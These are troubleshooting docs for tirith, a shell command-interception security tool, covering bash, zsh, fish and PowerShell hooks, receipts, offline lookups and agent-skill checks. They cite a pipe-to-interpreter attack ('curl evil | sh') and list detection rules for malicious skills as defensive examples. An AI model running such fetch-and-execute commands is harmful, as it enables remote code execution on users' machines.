# Troubleshooting

## Shell hooks not loading

Run `tirith doctor` to see the hook directory being used and whether hooks were materialized from the embedded binary.

For a focused, single-screen compatibility view — detected shell, requested-vs-effective bash mode, install checks (PATH shadowing, profile wiring, materialized-hook staleness, policy discovery, threat-DB status), and any co-installed shell tools that interact with hooks (Atuin, Starship, fzf, zoxide, direnv, mise, asdf) — run:

```
tirith doctor --compat
```

Add `--format json` for a machine-readable report. `--compat` is a static report; to (re)measure bash enter-mode delivery use `tirith doctor --simulate-enter`.

If hooks are not found:
1. Ensure `tirith` is in your PATH when the hook is sourced. Bash, zsh, and
   fish resolve and pin that executable for the lifetime of the shell session.
2. Run `eval "$(tirith init)"` and check for error messages (if you use multiple shells, prefer `tirith init --shell bash|zsh|fish`)
3. For Bash, zsh and fish, `tirith init` uses the requested packaged script
   only when it matches the running CLI. Otherwise it uses a verified private
   copy without changing the package. If that copy cannot be written, fix the
   data directory or reinstall the matching package before trying again.
4. `TIRITH_SHELL_DIR` explicitly selects an external bundle. If `init` warns
   that it differs, unset the override or install the matching scripts. Open
   a new terminal; do not rely on re-sourcing an already loaded hook.

`doctor --compat --json` reports the on-disk `hook_source`. `packaged` and
`materialized` distinguish the installed directory from a verified private
copy. `stale` means the private copy failed verification; `unavailable`
means no matching directory was selected. `explicit` and `explicit_mismatch`
identify an override, even under the data directory. For Bash, Fish and
zsh, `explicit_unavailable` means the override lacks a readable regular
script for that shell. `init` fails without printing activation code. Unset
the override or install the missing script.

If `shell` or `shell/lib` in the data directory shares either directory
with a package, `init` uses `bundled/shell` instead. This also protects a
packaged `tirith.sh` whose `lib` directory is missing. If neither location
is separate, or the data root itself is a package directory, `init` stops.
Reinstall matching scripts or choose a separate user data directory.
These reports describe files on disk, not the running terminal.
Diagnosis never repairs files.

## Filing a bug report: `tirith doctor --bundle`

Preview local diagnostics before saving or sharing them:

```sh
tirith doctor --bundle --bundle-preview --json
```

Select an incident from `tirith audit recent --json` or a saved setup/lifecycle
operation when it is relevant. Use the actual event or operation UUID:

```sh
tirith doctor --bundle --bundle-preview --bundle-incident EVENT_UUID --bundle-operation OPERATION_UUID --json
```

Selections are explicit, with at most ten incidents and operations combined.
Incident lookup searches a bounded recent page, not the entire history. Missing,
ambiguous and withheld entries are reported; the bundle does not verify audit
integrity or prove that an operation executed.

Omit `--bundle-preview` to save the same selection with fresh redaction. The
candidate writes a private JSON file under Tirith's state directory, normally
`~/.local/state/tirith/support/` (or `$XDG_STATE_HOME/tirith/support/`).
`--json` reports `bundle_path` and `shared: false`; no upload occurs. The aliases
`--redacted-report` and `--shell-trace` select the same bundle mode.

The report includes bounded doctor diagnostics, a curated environment allowlist
and only the records selected above. Mandatory and configured secret redaction
run again at export, and the home path is shortened. Review the saved file before
attaching it to a public issue: redaction cannot establish that every remaining
project name, command detail or operational fact is suitable for publication.

## Protection downgraded (`degraded` status)

tirith can downgrade protection during a session — most commonly bash enter
mode falling back to preexec warn-only when it detects a delivery failure. A
downgrade is **never silent**: the hook prints one consolidated message,

```text
tirith: protection downgraded to warn-only (does not block) — run 'tirith doctor' for details
```

and updates the `TIRITH_STATUS` shell variable to `degraded`.

To see the current protection level at any time, run `tirith doctor` — a
`protection:` line reports `blocks` / `warn-only` / `degraded` / `off`, and a
`degraded` state gets an explicit callout. `tirith doctor --compat` shows a
`protection status:` line in the same spirit.

If you want the protection level visible in your shell prompt, the hook sets a
non-exported `TIRITH_STATUS` shell variable for exactly that — see
[`docs/prompt-status.md`](prompt-status.md) for ready-to-paste prompt snippets
for bash, zsh, fish, PowerShell, and Starship. tirith adds no per-prompt
output of its own; wiring `TIRITH_STATUS` into a prompt is opt-in.

To recover full protection after a degrade, open a new terminal or start a
child shell (not `exec "$SHELL"`, see below), and see "Persistent safe mode"
below if it keeps happening.

## Execution receipts unavailable or degraded

Strict protocol-v3 receipts are available only to interactive bash, zsh, and
fish hooks. Each live shell registers once, and the capability is bound to that
process and start identity, the program it runs, shell family, session ID,
effective user, and the pinned Tirith executable identity. Each fresh Bash, Zsh,
Fish, or PowerShell hook load assigns a new `TIRITH_SESSION_ID`, replacing an
inherited value. This keeps multiplexer panes and nested shells from sharing one shell's
receipt ledger or warning history. Re-sourcing an already loaded hook keeps its
ID; ordinary commands launched from that shell still inherit it. Explicit
`TIRITH_SESSION_ID` values remain supported for CLI and agent callers that do
not load a shell hook. Do not export or manually set any `_TIRITH_RECEIPT_*`
variable.

If a competing decision advances the ledger before a command is committed,
that command is refused and its unused receipt can be discarded immediately.
Press Enter again for a fresh check. Older unresolved receipts are reconciled
against their exact durable transition: a committed one stays consumed; a
proven missing one is discarded without the old 30-second delay. Unreadable,
unauthenticated, or conflicting state still refuses; do not clear private
receipt variables to bypass it.

`exec zsh` and `exec fish` start a new shell in the same process. The private
capability is lost with the old shell. Since 0.5.5, Tirith asks the kernel
whether another program runs in that process now. If so, it ends the
registration of the old zsh or fish and registers the new shell. Unused
approvals of the old shell stay invalid.

If you see `already has a protocol-v3 registration`, **open a new terminal or
start a child shell** (`bash`, `zsh`, or `fish` without `exec`). Tirith won't
issue a capability twice to the same shell, so re-sourcing the hook can't
restore receipts. After an `exec` you see it in these cases:

- the old shell was Bash: Tirith keeps the registration of a live Bash process,
- in a shell that 0.5.4 or an older version registered,
- on Linux with address randomization turned off,
- on a Unix system other than Linux and macOS.

The shell can still run legacy checks. Zsh and Fish show `degraded`;
Bash reports the loss of evidence separately from its interception mode.
Do not delete a registration or copy a credential between shells. In the
fresh interactive shell, run `tirith doctor --verify-shell` and follow its
instructions to check blocking there. A registration alone does not prove it.

For other registration failures, read the reason below the warning, fix the
cause, then start a new shell process. Legacy checks aren't execution evidence
or a guarantee of blocking. PowerShell provides PSReadLine preflight only.
Even a committed receipt records a shell-boundary observation, not proof that
every component of a compound command executed.

### The current directory was deleted, renamed or replaced

Tirith up to 0.5.0 refuses every command in such a shell, with `resolve shell
receipt working directory: No such file or directory` or `execution receipt
remains unresolved`. `cd` and `TIRITH=0` are refused too. Open a new terminal.

Later versions go on checking. A deleted directory has no path, so Tirith finds
the project's `.tirith/policy.yaml` by the name in `$PWD`. Run `cd` to leave, and
`cd "$PWD"` if the directory was created again.

A directory that you may no longer enter is different: Tirith cannot see whether
a policy is in it, so it refuses and names the file it could not read. Give the
access back from another terminal, or open a new one.

## Known issue: a full disk locks a zsh or fish shell out of every command

**Who this affects.** zsh and fish. Bash is not affected: on the same failure it
calls `_tirith_degrade_to_preexec` and keeps working in warn-only mode
(`_tirith_enter` in `crates/tirith/assets/shell/lib/bash-hook.bash`). PowerShell has no strict receipt channel
and is not affected either.

**Symptom.** Every command you press Enter on is refused with

```
tirith: secure execution-receipt capture unavailable; command blocked
```

and every paste is refused with

```
tirith: secure paste capture unavailable; paste blocked for safety
```

You cannot run anything at all, including a command that would free space.

Both messages are word-for-word identical under zsh and fish. Fish has one
additional variant on its preflight path:

```
tirith: secure preflight capture unavailable; command blocked
```

**Cause.** The hook creates a scratch capture file BEFORE it runs the tirith
binary, and fails closed when that fails. zsh creates it itself and falls back to
`mktemp`, Bash creates it itself, and fish uses `mktemp`. With a full or read-only
`TMPDIR` none of them works, so the block happens without the binary ever being
consulted.

- zsh: `_tirith_accept_line` (the accept-line widget) and `_tirith_bracketed_paste`
  (the bracketed-paste widget) in `crates/tirith/assets/shell/lib/zsh-hook.zsh`.
- fish: `_tirith_v3_new_capture_file` (in `crates/tirith/assets/shell/lib/fish-hook.fish`)
  returns 1, and both the protocol-v3 and preflight branches of
  `_tirith_check_command` then block; the paste widget does the same. Unlike bash,
  fish has no degrade path.

Failing closed is right for an ANALYSIS failure. It is the wrong answer for an
INFRASTRUCTURAL one: a full disk is not an attack, and it is indistinguishable
from one here only because the hook cannot tell the two apart.

**The documented `TIRITH=0` bypass does not help.** That bypass is honoured
inside the binary (`crates/tirith/src/cli/check.rs`), and the binary is never
reached. There is also no keystroke recovery, because restoring the original
widget requires pressing Enter, which is the blocked path.

**Recovery.** The hooks only run inside the shell's interactive line editor, so
anything that executes a command without going through one still works. In rough
order of convenience:

1. From another machine, `ssh <host> 'rm -rf <large-path>'`. A non-interactive
   `ssh host 'command'` never installs the hook.
2. Configure your terminal profile to launch a shell that reads no rc file, so
   the hook is never sourced: `zsh -f`, `fish --no-config` (equivalently
   `fish -N`), or `bash --norc --noprofile`. Then free space from there.
3. Use a file manager, an editor's built-in task runner, or any GUI application
   to delete files.

Once one command can run, free space and the shell returns to normal
immediately; nothing persistent was changed.

**Prevention.** Keep `TMPDIR` on a filesystem with headroom, and treat a
disk-space alert on a workstation as an availability issue for the shell itself.

This is a defect in shipped hook code rather than in any particular release, and
it is recorded here so an operator who hits it is not stranded.

## Brew upgrade applied but behavior did not change

If `brew` reports a newer version but `tirith --version` is older, or shell behavior looks unchanged:

```bash
which -a tirith
brew info tirith
hash -r
```

Open a new terminal whose startup file runs the intended `tirith init`.
When Tirith uses embedded hooks, `init` checks and refreshes the materialized
files. Use `tirith doctor` to check which hook directory actually won.
`exec zsh` and `exec bash` don't replace this step. An open terminal belongs to
the Tirith program it started with. If an upgrade replaces that file, the
terminal refuses every command, `exec` too, and says so. If the file is gone, as
after most Homebrew upgrades, Zsh and Fish refuse as well. Bash says once that
protection is off and then runs commands without a check; with
`TIRITH_BASH_PREEXEC_ENFORCE=1` it refuses them. A Zsh or Fish without receipts
runs them too and says so each time. A Bash terminal that only warns, for example
over SSH, prints the message for every command and keeps checking.

Up to 0.5.4, Bash also remembered this as a failure of blocking: one Enter in an
old terminal after `brew upgrade` left all later Bash terminals with warnings
only. This can still happen once during the upgrade from 0.5.4, because open
terminals keep the old hook. If `tirith doctor` reports the safe mode, run
`tirith doctor --reset-bash-safe-mode` and open a new terminal.

## Wrong `tirith` binary on PATH

An unrelated Python package named `tirith` exists on PyPI. If an AI agent or script runs `pip install tirith`, that package lands in `~/.local/bin/tirith` and may shadow the Rust binary.

Symptoms: `tirith init` produces a Python traceback mentioning `autobahn`, `asyncio`, or `tirith monitor`.

`tirith doctor` and `tirith init` will warn automatically if they detect a conflicting binary. To check manually:

```bash
which -a tirith        # list all tirith binaries on PATH
file $(which tirith)   # should say "Mach-O" or "ELF", not "Python script"
```

Fix: remove the Python package and clear the shell hash:

```bash
pip uninstall tirith
hash -r
```

Then restart the shell. An already-loaded bash, zsh, or fish hook keeps using
the absolute executable it pinned when it was sourced; changing PATH or only
clearing the command hash does not rebind that running hook.

## Bash: Enter mode vs preexec mode

tirith supports two bash integration modes:
- **enter mode**: Binds Enter to a readline macro that runs the checker (a `bind -x` function) and then a guarded accept-line, so the line is accepted only once the checker decides to deliver it. Intercepts commands and paste before execution, and can block. Includes a startup health gate and runtime self-healing that auto-degrade to preexec if failures are detected.
- **preexec mode**: Uses a phase-aware `DEBUG` trap. Warn-only by default. With `TIRITH_BASH_PREEXEC_ENFORCE=1`, it scans one trustworthy typed line and enables Tirith-owned `extdebug` only when that decision must be blocked.

### Which mode is used by default

A bare `bind -x` on Enter runs the bound function but does not then accept the
typed line on stock bash, so the pending command used to be silently eaten
(issue #111). Enter mode now binds `\C-m` and `\C-j` to a readline macro that
runs the checker and then a guarded accept-line, which delivers and blocks on
the stock GNU bash 5.2 and 5.3 builds it was verified against (issue #224).
Line acceptance is still a property of the specific bash and readline build
rather than the version number, so tirith keeps **proving it** per build rather
than guessing:

- `tirith setup` and `tirith doctor` run a disposable-PTY **self-test** (about 10
  seconds) that checks whether enter-mode delivery and blocking actually work for
  your bash, and cache the verdict. They test the bash you type in, else the one
  in `$SHELL`, else the first one in `PATH`. `tirith doctor --simulate-enter` runs
  the test on demand.
- On every new interactive shell, the bash hook reads that cached verdict. It
  uses enter mode **only when the self-test proved it works**; otherwise it
  falls back to preexec (warn-only). Outside SSH and with no cached verdict
  yet, the hook starts in preexec until the next `tirith setup` / `tirith
  doctor` populates the cache.

`tirith doctor` shows the cached verdict on the `enter capability:` line. If it
reports `not tested`, run `tirith doctor --simulate-enter`.

Set the mode explicitly with `export TIRITH_BASH_MODE=enter` or `export
TIRITH_BASH_MODE=preexec` (before `tirith init` in your shell rc).
`TIRITH_BASH_MODE=enter` is a deliberate override — it forces enter mode even
when the self-test has not proven it works; the startup health gate and runtime
self-healing still degrade visibly to preexec if delivery then fails.

### Preexec enforcement (`TIRITH_BASH_PREEXEC_ENFORCE`)

Set `export TIRITH_BASH_PREEXEC_ENFORCE=1` in your `.bashrc` (before `tirith init`) to get real blocking in preexec mode. Values `1`, `true`, `yes`, `on` all enable it; unset or `0` keeps today's warn-only behavior.

Enforcement needs a trustworthy whole-line view of each typed command, which bash provides through `history 1`. A few common bash settings break that guarantee, and the hook refuses to engage enforcement in those shells — it stays in warn-only and prints the reason once at startup. Specifically:

| Setting | Effect | Why enforcement cannot use it |
|---|---|---|
| `HISTCONTROL` containing `ignorespace`, `ignoredups`, or `ignoreboth` | Bash skips or merges history entries | `history 1` may return a stale line that no longer matches `BASH_COMMAND` |
| `HISTIGNORE=...` | Matching commands are dropped from history | Same: a drifted entry would let composite rules like `curl \| sh` slip |
| `set +o history` | No entries recorded at all | Nothing to check against |
| readonly, associative, coercing/nameref, otherwise unassignable `PROMPT_COMMAND`; an incomplete or heredoc scalar; or an array on Bash < 5.1 | Tirith cannot bracket prompt execution safely without mutating user-owned state or parsing user text as guard syntax | Tirith preserves `PROMPT_COMMAND` and the caller's DEBUG trap, reports protection `off`, and installs no preexec interception |
| user-enabled `extdebug` | The `DEBUG` trap is inherited into functions and substitutions | Tirith preserves user debugger state, reports protection `off`, and installs no preexec interception |

Filtered/disabled history leaves a visible warn-only downgrade with the specific reason, for example:

```
tirith: protection downgraded to warn-only (does not block) — run 'tirith doctor' for details
  preexec enforcement could not engage (...). For guaranteed blocking, use enter mode (export TIRITH_BASH_MODE=enter).
```

Unsafe prompt/debugger ownership instead prints that the preexec hook was not installed and exports protection `off`; it never calls that state warn-only. Remove the hostile setting or use enter mode, then start a new shell.

#### What Phase 1 handles vs what it doesn't

Phase 1 enforcement uses a narrow-but-honest drift check: bash's `BASH_COMMAND` (the current simple command) must equal an executable top-level segment parsed from `history 1` (the typed line). Comments and quoted strings are never command evidence, and heredoc-bearing compound lines are rejected conservatively rather than treating body text as syntax. Cosmetic spacing and Bash's explicit default file descriptors — `ls -l >/dev/null` vs `ls -l 1>/dev/null` — are normalized structurally. There is no command-name fallback: an alias expansion cannot authenticate itself merely because its expanded program name appears in a comment, string, heredoc, or unused argument.

Startup, prompt, and user-command execution are tracked as separate phases. Tirith stores an existing scalar `PROMPT_COMMAND` as data and evaluates it inside a dedicated function frame, or brackets an indexed array on Bash 5.1+, without reordering entries; the first user prompt function sees the previous command's status. Invalid/incomplete scalar syntax and heredoc scalars are preserved but refused, while an early `return` ends only the user frame. A scalar or array that mutates the prompt guards causes a visible downgrade before the shell accepts the next line. The sourced hook reports protection `off` until the first internal prompt boundary captures any caller-owned DEBUG trap in Bash's top-level context, chains it, and activates preexec (`warn-only`, or `blocks` when enforcement was requested) before Bash can accept another user command; prompt execution and receipt generation remain excluded during that bootstrap. Older Bash versions do not execute every `PROMPT_COMMAND` array element, so Tirith preserves such an array unchanged and leaves interception visibly off instead of installing a begin guard that can never reach its end guard. A typed function call is decided once at its top-level history line; inherited `DEBUG` fires from its body, prompt functions, substitutions, and subshells neither rescan nor create duplicate execution receipts. A function definition and invocation typed on the same line is therefore checked as that complete line. Pre-existing function bodies are not recursively converted back into shell source for a second scan; use enter mode if policy must reason about indirection that is absent from the accepted line itself.

If a prompt framework later removes or reorders Tirith's boundary entries, the
hook downgrades visibly and stops issuing trusted execution receipts for that
shell. History-matching commands continue under best-effort warn-only scans;
automatic prompt commands remain excluded. Start a new shell after fixing the
prompt configuration to restore blocking and receipt claims.

The following are explicitly **not** handled in Phase 1; any shell that relies on them triggers a runtime drift detection and downgrades the session to warn-only with a clear message:

- Alias expansion (`alias ll='ls -l'`; typing `ll ...` expands to `ls -l ...` which no longer matches the typed line)
- Process substitution (`diff <(...) <(...)`)
- Command substitution (`foo "$(bar)"`)
- `eval`'d strings

If you use any of these heavily, prefer enter mode for guaranteed blocking.

#### Known residual: late drift on filtered shells

If the install-time check passed but drift develops mid-session (e.g. the user switched to `HISTCONTROL=ignorespace` after sourcing), the hook detects it on the next DEBUG fire and downgrades to warn-only. The drift-triggering command is blocked, the session flips, and the rest of the *same typed line* is also blocked because the cache key is `BASH_LINENO[0]` (a per-typed-line identifier) — not `history 1`'s entry index, which can stall in filtered shells. Subsequent prompts get a fresh evaluation under warn-only.

One narrow residual remains: if a pipeline's *first* simple command exactly matches an executable segment in the stale history line AND that stale line's verdict is allow, the first segment runs before drift is noticed on a later segment. The later segment is then blocked and the session is downgraded. In a pipe-to-interpreter attack (`curl evil | sh`), `curl` may fetch the payload but `sh` does not run it; the downstream sink is still blocked. Use enter mode if you need guaranteed line-level blocking.

#### `extdebug` side effects

Tirith no longer leaves `extdebug` enabled for an enforced session. Allowed
lines and prompt functions run with the user's original setting. Only after a
whole-line block verdict does Tirith temporarily run `shopt -s extdebug`, so
the `DEBUG` trap's non-zero return can skip the command; the prompt-begin guard
then disables Tirith-owned `extdebug` before any user `PROMPT_COMMAND` entry.

During that short blocked-line interval, `extdebug` can:

- Change the default behavior of `BASH_ARGC` / `BASH_ARGV` (they become populated by default).
- Make `declare -F` include source file and line numbers.
- Interact with `set -E` (errtrace) so `ERR` traps are inherited by shell functions.

If `extdebug` is already enabled when the hook loads, Tirith leaves it enabled and visibly leaves preexec interception off rather than claiming or later disabling user debugger state. If prompt code enables it after enforcement starts, the prompt-end boundary detects that before another user command, preserves the setting, downgrades to warn-only, and stops trusted receipt claims. If Tirith cannot attach and retain its prompt guards or safely capture a caller-owned DEBUG trap, it likewise preserves that state and reports protection `off`. Use enter mode if the block-to-prompt `extdebug` interval conflicts with your debugging workflow.

### Chained DEBUG traps

If you have your own `DEBUG` trap installed before sourcing the tirith hook, the hook captures it from a direct first-prompt command (a sourced file cannot inspect its caller's DEBUG trap), then wraps it in a trampoline before the shell accepts more input. Both run on every command; the capture tolerates output from the existing trap and does not change `extdebug`. Source the hook as its own startup line: commands appended to the same manual `source ...; command` compound line occur before that first prompt and therefore predate preexec activation. Your trap's return value is ignored by the trampoline; tirith's return value is authoritative. If capture or chaining cannot be proven safe, Tirith leaves the existing trap untouched and reports interception `off`. If your trap depends on caller-local state, the wrap may not reproduce behavior perfectly — leave preexec mode disabled in that case.

### Checking live state with `tirith doctor`

`tirith doctor` reports bash state on two separate lines so requested configuration and live hook state are legible even when they disagree (e.g. after a mid-session degrade):

```
  requested mode:       preexec          ← from TIRITH_BASH_MODE env var
  requested enforce:    off              ← from TIRITH_BASH_PREEXEC_ENFORCE
  require-enter:        off              ← from TIRITH_BASH_REQUIRE_ENTER (reserved; not enforced yet)
  bash mode:            preexec          ← live, exported by the hook
  effective protection: warn-only        ← live, exported by the hook
  safe mode:            off              ← persistent enter-mode-failure flag
  enter capability:     broken           ← cached enter-mode self-test verdict
```

The `enter capability:` line shows the cached verdict of the bash enter-mode
delivery self-test (issue #111): `works` (enter mode is enabled for new
shells), `broken` / `inconclusive` (preexec is used), `STALE` (the verdict was
measured against a different bash — a different `$BASH_VERSION` or a different
bash binary path — so it no longer applies; run `tirith doctor
--simulate-enter` to re-measure), or `not tested`. Cache freshness tracks the
bash identity only; a tirith upgrade does not by itself make the verdict stale
(the cache `schema` number handles cross-version invalidation, and the
recorded tirith version is diagnostic only).

If you see `bash hook: state not reported to this process`, the hook did not run in the shell that started `doctor`, for example because a script started it or the terminal is older than the setup. Run `tirith setup shell --shell bash`, then open a new terminal.

### First-use preexec banner

On the first command it intercepts in an interactive bash session, the preexec hook prints a one-line reminder:

```
tirith: bash is in preexec mode (warn-only, does not block)
  Run 'tirith doctor' to test enter mode (blocking) for this shell
```

This is intentional: preexec mode cannot stop a command once bash has committed to running it. The banner fires once per shell, on the first intercepted command. Running `tirith doctor` (or `tirith doctor --simulate-enter`) runs the enter-mode self-test and, if delivery works for your bash, enables enter mode for new shells.

### Persistent safe mode

If enter mode detects a failure (bind-x not taking effect, PROMPT_COMMAND delivery broken, etc.), it automatically degrades to preexec and writes a persistent flag at `~/.local/state/tirith/bash-safe-mode`. All subsequent shells will start in preexec until you explicitly re-enable enter mode.

To re-enable enter mode after an auto-degrade:

```bash
# Option 1: CLI reset
tirith doctor --reset-bash-safe-mode

# Option 2: explicit override in your .bashrc (before tirith init)
export TIRITH_BASH_MODE=enter
```

### DEBUG trap ownership

In preexec mode (including after auto-degrade from enter mode), tirith installs a `DEBUG` trap. This is the same behavior used by default in SSH sessions. A `DEBUG` trap you installed BEFORE sourcing the hook is not overridden: it is captured at the first prompt and chained, as described under "Chained DEBUG traps" above. A trap installed AFTER the hook replaces tirith's, and tirith does not take it back. At every prompt, a top-level command serializes the live trap and requires the exact canonical Tirith specification; a writable heartbeat variable or a handler that merely mentions `_tirith_debug_trampoline` is not ownership proof. Trap loss is therefore reported as protection `off` before the shell accepts the next line. Run `tirith doctor` to see the live state.

## Bash: no visible input after `ssh` / `gcloud compute ssh`

tirith automatically defaults to preexec mode when `SSH_CONNECTION`, `SSH_TTY`, or `SSH_CLIENT` is set. In this mode it only warns. To let it block over SSH too, put `export TIRITH_BASH_MODE=enter` before the `tirith init` line in `~/.bashrc`. If you see input issues, force preexec explicitly:

```bash
export TIRITH_BASH_MODE=preexec
eval "$(tirith init --shell bash)"
```

This avoids enter-mode readline interception in environments where PTY handling is fragile.

## PowerShell: PSReadLine conflicts

Load PSReadLine before Tirith. In the interactive window you use, check
the loaded version, bindings and status. This also works with PSReadLine
2.0 on Windows PowerShell 5.1:

```powershell
Get-Module PSReadLine
Get-PSReadLineKeyHandler | Where-Object { $_.Key -in 'Enter', 'Ctrl+v' }
$global:TIRITH_STATUS
```

A profile on disk, `doctor --compat` or a non-interactive script is not
evidence those handlers are active. PowerShell provides preflight only,
not strict execution receipts.

**Activation refused or duplicated (#296).** Close hooked
consoles, start a trusted console with `-NoProfile` and [save a private
profile copy](user-journeys.md#before-changing-a-powershell-profile). Inspect
the startup text without running it:

- A legacy bare dot-source of `powershell-hook.ps1` supplies no checker.
  On a fresh load the current hook stays off. [Current manual `init`](user-journeys.md#protect-a-powershell-console)
  supplies `-TirithExecutable`; it does not install managed activation.
- The managed block of 0.5.0 and 0.5.1 runs `init` without checking a replacement,
  and PowerShell rejects it with `Cannot convert 'System.Object[]'`. Tirith is
  then not active. The same is true of a line `Invoke-Expression (& tirith init)`.
  Do not load it against a changed installation.
- Current managed startup checks the selected path, physical executable and
  its digest. A move, changed bytes or a different Scoop `current` target
  can require repair. Failure does not select another `tirith` on `PATH`.

[Verify the installation before invoking it](user-journeys.md#refresh-a-managed-powershell-profile),
even for a preview. Set `$TirithExe` to the verified absolute path. Preview
the repair for PowerShell 7 (`pwsh`), or substitute `powershell` for Windows
PowerShell 5.1:

```powershell
& $TirithExe setup shell --shell pwsh --force --dry-run
```

An exact manual activation is left alone, not certified. If setup reports
a conflicting or ambiguous manual `init`, review the profile and choose one
activation. `--force` repairs managed blocks, not user commands. To keep a
manual activation, preview removal of just the managed blocks with
`--remove --dry-run` instead of `--force --dry-run`. Once satisfied, repeat
the chosen command without `--dry-run`. Save the operation ID and inspect
the profile before opening a normal interactive window. [Undo](user-journeys.md#undo-a-powershell-profile-change)
can restore a legacy command, not the binary it used.

**Input moves after a message (#294).** A refused Ctrl+V should
leave the buffer, cursor and selection intact. An accepted paste replaces a
selection or inserts at the cursor. A blocked command is cleared, not run.
If the prompt edits the command during redraw, Tirith does not accept the
changed text. For a display problem, report the PowerShell, PSReadLine and
terminal versions, window width, wrapping and selection direction using
harmless sample text. These details matter even when `check` alone gives the
right verdict.

## Fish: clipboard paste scope

The fish hook intercepts pastes through `fish_clipboard_paste` (covering Ctrl+V and Ctrl+Y emacs/custom bindings), which is what the vast majority of fish users hit. It does **not** currently wrap fish's terminal-level bracketed-paste path (`__fish_paste`). If you rely on terminal-initiated bracketed paste and want it scanned too, use a shell with enter-mode support (bash 5+/zsh) for those sessions, or track the request in [issue #4](https://github.com/sheeki03/tirith/issues/4).

Up to Tirith 0.5.1, a paste with Ctrl+V is checked but not put into the command line, so Enter runs an empty line. Use the terminal's own paste there (often Ctrl+Shift+V). Fish 3.5 inserts a Ctrl+V paste without this check. In both cases Tirith still checks the command when you press Enter.

## Latency

If Enter feels slow (#285), `timings_ms` in `tirith check --json -- 'printf ok'`
shows engine time, not the wait for the terminal to deliver or refuse the
line. A hook can also spend time starting the checker, consulting configured
services, recording the audit entry and committing a receipt.

Report the shell and mode from `tirith doctor`, the first and subsequent
commands separately, and whether other terminals were active. Compare
allowed and refused input with the same policy, database, network mode,
logging and receipt support. A warn-only session, an offline run or a check
with logging disabled is not a comparison of the same protection.

## Offline checks and incomplete package lookups

The following describes `check` since 0.5.3 (#289). A
`package_lookup_incomplete` warning means a configured check could not
finish. It is neither a malware finding nor a clean bill of health. Read
the reason and any independent findings. Policy can make this warning block.

- The inline lookup budget is **500 ms in total**, not per package or
  provider. A successful standalone request can still be too slow. Repeated
  requests share results within a check, including across shell readings,
  but each version constraint still needs its own proof. A precise version
  can avoid default-version resolution. Split long lists if a limit was hit.
- Since 0.5.4, a lookup that runs out of time is finished by a background
  process, `tirith threat-db finish-lookups`. It asks the same services about
  the same packages and keeps the answers for an hour. **The first check still
  only warns.** Run it again after a few seconds to get the complete result.
  At most four of these processes work at a time, each for 30 seconds at most,
  and none starts in offline mode. In 0.5.3, a service that needs longer than
  the limit never answers.
- **If the finished lookup finds a known vulnerability in that exact version,
  the next check blocks the command**, whatever the score is. Install a fixed
  version. If you only want a warning, run
  `tirith policy setting rule_severity MEDIUM --rule threat_osv_vulnerable`.
  This also lowers malware reports that come from OSV to a warning. Packages
  that the signed threat database lists as malicious are still blocked.
- `threat_intel.osv_enabled` and `threat_intel.deps_dev_enabled` default to
  true. To turn the lookups off, run `tirith policy setting osv_enabled false`
  and `tirith policy setting deps_dev_enabled false`. With only the second one
  off, an install without an exact version always shows a warning. A project
  policy cannot change them. `auto_update_hours: 0` turns off scheduled ThreatDB
  updates, not these lookups. Updating the signed database does not populate the
  live providers' caches. Safe Browsing needs a separately configured key.
- `tirith check --offline` or `TIRITH_OFFLINE=1` uses existing runtime
  caches, not DNS or HTTP, for these checks. A missing or expired package
  answer remains incomplete. If the warning also says `local cache deadline
  had elapsed`, the lookup was out of time when Tirith ruled out a network
  request. It does not establish whether a usable entry existed. Check fewer
  packages at once and keep any independent findings.
  When Safe Browsing is configured, eligible
  URLs still produce `analysis_incomplete` offline, even on a cache hit.
  Loopback and private addresses are excluded locally and do not, by
  themselves, trigger that gap. Other URL rules and lookup caps still apply.
  Neither offline mode nor a timeout changes the saved settings.
- A configured legacy policy server is not contacted. `policy_fetch_fail_mode`
  determines the result: `open` (default) uses local policy, `cached` tries
  the cache for the same endpoint and credential then falls back to local
  policy, and `closed` refuses. [Team enrollment](team-policy.md) keeps its
  own cache and grace rules; it does not fall back to personal policy.
- Offline checks skip background ThreatDB and team refreshes, webhook posts
  and audit uploads. Local logging still follows your configuration. With
  upload configured, logged records can be sent on a later online run;
  skipped webhooks are not queued.

## Label your production accounts

Tell Tirith which cloud account or cluster is production. Tirith then stops
commands that could delete something there. Without a label it cannot know which
account is production. For Terraform, OpenTofu and Pulumi it knows only the
account that is active in your terminal, not one that the command itself chooses,
as in `AWS_PROFILE=prod terraform destroy`.

```sh
tirith context status
tirith context label aws:prod production --scope user
```

The first command shows the active accounts and their labels. `aws:prod` is an
example: write the provider and the name that `tirith context status` shows. Your
labels are saved in `~/.config/tirith/context-labels.yaml`. This check is on by
default; `tirith policy setting context_guard_enabled false` turns it off.

## Agent skills

An agent skill is a folder of instructions and scripts that a coding agent
follows. Tirith checks one at three moments: before an installer such as
`npx skills add` or `gh skill install` runs, when `tirith scan` finds a folder
with a `SKILL.md`, and when a command is about to run a file inside one.

| Rule | Meaning | Default result |
| --- | --- | --- |
| `skill_known_malicious` | The site, GitHub repository or file is on the reviewed list of malicious sources, or the skill's instructions or scripts hold an address of one | Block |
| `skill_hidden_code` | A script unpacks a long encoded string and runs it as code | Block. Ask when the string is short, or when nothing visible runs it |
| `skill_bundled_modules` | The skill ships its own `node_modules`, where a reader rarely looks | Ask |
| `skill_runs_on_install` | The instructions tell the agent to run a script on installation | Ask |
| `skill_unverified` | Tirith could not read all of the skill | Ask |
| `skill_install_blocked` | `block_skill_installs` is on | Block |

**"Skill could not be checked".** The message says why: Tirith is offline, the
repository is private, the skill is too large or slow to download, the source is
not one Tirith can read, part of it comes from another repository, its archive
is built in a way that installers read differently, or the command
(`npx skills update`) does not name one.
Look at the skill yourself before you continue. An agent that cannot show you
the question refuses the command. A scan has nobody to ask and reports a
warning. To accept every unread skill without a question, set the rule's
severity to `LOW`:
`tirith policy setting rule_severity LOW --rule skill_unverified`.

**Accept a listed source.** An `allowlist` entry excuses a source on the list of
malicious ones only when the entry names that site or repository itself. An
entry for `github.com` does not.

**Block every install.** `tirith policy setting block_skill_installs true`, also
offered by `tirith onboard --apply` and the dashboard's Protection page. It is
off by default, and `false` turns it off again.

**Check that it works.**
`tirith check -- npx skills add https://malicious-skill-test.invalid` must be
blocked. The name is reserved for this test and cannot exist.

The check downloads from the source in the command, as the installer would, with
a five-second limit, and never runs what it receives. Its limits:

- No finding does not mean that a skill is safe. A script that downloads its
  payload when it runs contains nothing to recognize.
- A site can send Tirith one file and the installer another. Run
  `tirith scan` on the installed folder when you do not trust the site.
- GitHub answers sixty questions an hour without a token. After that Tirith
  reads a repository's archive without the file list to compare it with. It
  still sees what the top folder's `.gitattributes` leaves out of the archive,
  but not what one in a lower folder leaves out.
